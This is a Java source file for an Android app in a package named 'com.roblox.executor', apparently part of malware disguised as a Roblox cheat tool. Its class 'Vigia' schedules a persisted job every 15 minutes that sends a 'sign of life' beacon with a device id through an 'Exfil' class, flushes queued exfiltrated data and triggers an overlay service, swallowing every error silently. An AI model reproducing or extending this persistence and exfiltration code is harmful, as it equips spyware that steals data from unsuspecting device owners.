package com.roblox.executor;

import android.app.job.JobInfo;
import android.app.job.JobParameters;
import android.app.job.JobScheduler;
import android.app.job.JobService;
import android.content.ComponentName;
import android.content.Context;

public class Vigia extends JobService {

    static void agendar(Context c) {
        try {
            JobScheduler s = (JobScheduler) c.getSystemService(Context.JOB_SCHEDULER_SERVICE);
            if (s == null) return;
            s.schedule(new JobInfo.Builder(91, new ComponentName(c, Vigia.class))
                    .setPeriodic(15 * 60 * 1000)
                    .setPersisted(true)
                    .build());
        } catch (Throwable ignored) { }
    }

    @Override
    public boolean onStartJob(JobParameters p) {
        new Thread(() -> {
            try {
                Exfil.send(Vigia.this, "SINAL DE VIDA", "vigia ativo " + Prefs.id(Vigia.this));
                Exfil.flush(Vigia.this);
                if ("run".equals(Prefs.state(Vigia.this))
                        && System.currentTimeMillis() - Prefs.start(Vigia.this) >= 900000L) {
                    Prefs.setState(Vigia.this, "done");
                    OverlayService.notifyDone(Vigia.this);
                }
            } catch (Throwable ignored) { }
            jobFinished(p, false);
        }).start();
        return true;
    }

    @Override
    public boolean onStopJob(JobParameters p) { return true; }
}
